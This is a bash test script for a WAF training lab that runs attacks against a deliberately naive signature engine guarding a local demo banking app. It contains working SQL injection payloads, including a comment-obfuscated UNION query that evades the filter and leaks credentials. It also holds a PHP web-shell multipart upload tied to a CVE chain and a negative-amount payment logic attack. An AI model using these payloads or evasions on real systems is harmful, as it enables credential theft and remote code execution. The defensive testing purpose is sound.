#!/usr/bin/env bash
# Rehearses the lab against waf-stub.js (a deliberately NAIVE signature engine).
#
# What it demonstrates:
#   - a substring-matching WAF stops the textbook payloads
#   - the SAME attack, normalised differently, walks straight through
#   - a business-logic attack is never seen at all
#
# Start the pair first:
#   PORT=3000 node server.js &
#   WAF_PORT=3001 UPSTREAM_PORT=3000 node waf-stub.js &
#   ./test-waf-stub.sh http://127.0.0.1:3001
set -u
W="${1:-http://127.0.0.1:3092}"
APP="${2:-http://127.0.0.1:3091}"
J="$(mktemp)"; pass=0; fail=0
ok()  { echo "  PASS  $1"; pass=$((pass+1)); }
bad() { echo "  FAIL  $1 — $2"; fail=$((fail+1)); }
code() { curl -s -o /dev/null -w '%{http_code}' "$@"; }
has()  { case "$1" in *"$2"*) ok "$3";; *) bad "$3" "got: ${1:0:180}";; esac; }
not()  { case "$1" in *"$2"*) bad "$3" "unexpected: $2";; *) ok "$3";; esac; }

echo "== 0. stub is up and forwarding =="
has "$(code "$W/api/health")" "200" "health passes through the stub"

echo "== 1. legitimate traffic is not collateral damage =="
has "$(code "$W/demo-console")" "200" "console page allowed"
has "$(code -H 'content-type: application/json' -d '{"username":"dthompson","password":"nimbus2025"}' "$W/api/login")" \
    "200" "legitimate login allowed"
curl -s -c "$J" -o /dev/null -H 'content-type: application/json' \
  -d '{"username":"dthompson","password":"nimbus2025"}' "$W/api/login"
has "$(code -b "$J" "$W/api/statements?q=Amazon")" "200" "harmless search allowed"
has "$(code -b "$J" -H 'content-type: application/json' -d '{"from_account":1,"to_account":4,"amount":500}' "$W/api/pay")" \
    "200" "positive transfer allowed"

echo "== 2. textbook payloads are blocked =="
r=$(curl -s -D- -o /dev/null -H 'content-type: application/json' \
  -d "{\"username\":\"' OR '1'='1' --\",\"password\":\"x\"}" "$W/api/login")
if printf '%s' "$r" | head -1 | grep -q "403"; then ok "tautology login blocked (403)"; else bad "tautology" "not 403"; fi
if printf '%s' "$r" | grep -qi "x-waf-stub: 200002001"; then ok "blocked by tautology signature"; else bad "signature id" "wrong id"; fi
body=$(curl -s -H 'content-type: application/json' \
  -d "{\"username\":\"' OR '1'='1' --\",\"password\":\"x\"}" "$W/api/login")
if printf '%s' "$body" | grep -qi "support ID"; then ok "block page carries a support ID"; else bad "block page" "no support ID"; fi

r=$(curl -s -D- -o /dev/null -b "$J" --get \
  --data-urlencode "q=' UNION SELECT username || ':' || password FROM customers --" "$W/api/statements")
if printf '%s' "$r" | head -1 | grep -q "403"; then ok "UNION exfiltration blocked (403)"; else bad "UNION" "not 403"; fi

echo "== 2b. PHP2Shell (CVE-2026-109618/109619) is cut at the edge =="
echo "        The chain's stage-1 request must carry a PHP_SESSION_UPLOAD_PROGRESS"
echo "        multipart field. Legitimate clients essentially never send it, so one"
echo "        signature kills the whole chain regardless of PHP patch level."
p2smp=$(mktemp)
printf -- '%b' '------p2sE\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n<?php system($_GET["c"]); ?>\r\n------p2sE\r\nContent-Disposition: form-data; name="PHPSESSID"\r\n\r\np2sEDGE01\r\n------p2sE--\r\n' > "$p2smp"
r=$(curl -s -D- -o /dev/null -H 'Content-Type: multipart/form-data; boundary=----p2sE' \
      --data-binary "@$p2smp" "$W/php/probe")
if printf '%s' "$r" | head -1 | grep -q "403"; then ok "stage-1 upload blocked at the edge (403)"
else bad "PHP2Shell" "not 403 — the chain would reach the origin"; fi
if printf '%s' "$r" | grep -qi "x-waf-stub: 200002901"; then ok "blocked by the upload_progress signature"
else bad "PHP2Shell signature id" "wrong id"; fi
rm -f "$p2smp"
has "$(code "$W/php/probe")" "200" "an ordinary GET to the same path still passes"
echo "        ^ the signature is on the field, not the URL: the page stays reachable,"
echo "          the exploit request shape does not."


echo "== 3. the same attack, normalised differently, is NOT blocked =="
EVADE="'/**/UnIoN/**/SeLeCt/**/username||':'||password/**/FrOm/**/customers/**/WhErE/**/''/**/LiKe/**/'"
r=$(curl -s -b "$J" --get --data-urlencode "q=$EVADE" "$W/api/statements")
has "$r" '"ok":true' "comment-obfuscated UNION passes the stub"
if printf '%s' "$r" | grep -qE 'dthompson:nimbus2025'; then ok "and it still exfiltrates credentials"
else bad "evasion leak" "no credential pair"; fi
echo "        ^ this is what a real policy with URL normalisation + payload"
echo "          normalisation must catch. The stub cannot."

echo "== 4. business logic is invisible to a signature engine =="
r=$(curl -s -b "$J" -H 'content-type: application/json' \
  -d '{"from_account":1,"to_account_no":"4001 2233 0002","amount":-10000}' "$W/api/pay")
if [ "${STUB_POLICY:-off}" = "on" ]; then
  not "$r" '"ok":true' "with the policy attached the negative payment is refused"
else
  has "$r" '"ok":true' "negative payment passes the stub (no policy attached)"
  echo "        ^ no SQL, no metacharacters. Only an edge service policy"
  echo "          inspecting field semantics can refuse this."
fi

echo "== 5. upstream failure is reported, not swallowed =="
has "$(code -H 'content-type: application/json' -d '{"username":"x","password":"y"}' "$W/api/login")" \
    "401" "app-level rejection still reaches the client through the stub"

if [ "${STUB_POLICY:-off}" = "on" ]; then
  echo "== 6. service policy beat (POLICY=on) =="
  body=$(curl -s -b "$J" -H 'content-type: application/json' \
    -d '{"from_account":1,"to_account_no":"4001 2233 0002","amount":-10000}' "$W/api/pay")
  has "$body" "Blocked by F5 Distributed Cloud service policy" "negative payment denied by policy"
  has "$body" "greater than zero" "denial names the rule"
  has "$(curl -s -b "$J" -H 'content-type: application/json' \
    -d '{"from_account":1,"to_account_no":"4001 2233 0002","amount":2500}' "$W/api/pay")" \
    '"ok":true' "positive transfer still allowed through the policy"
fi

echo
echo "--- $pass passed, $fail failed ---"
rm -f "$J"
[ "$fail" -eq 0 ]
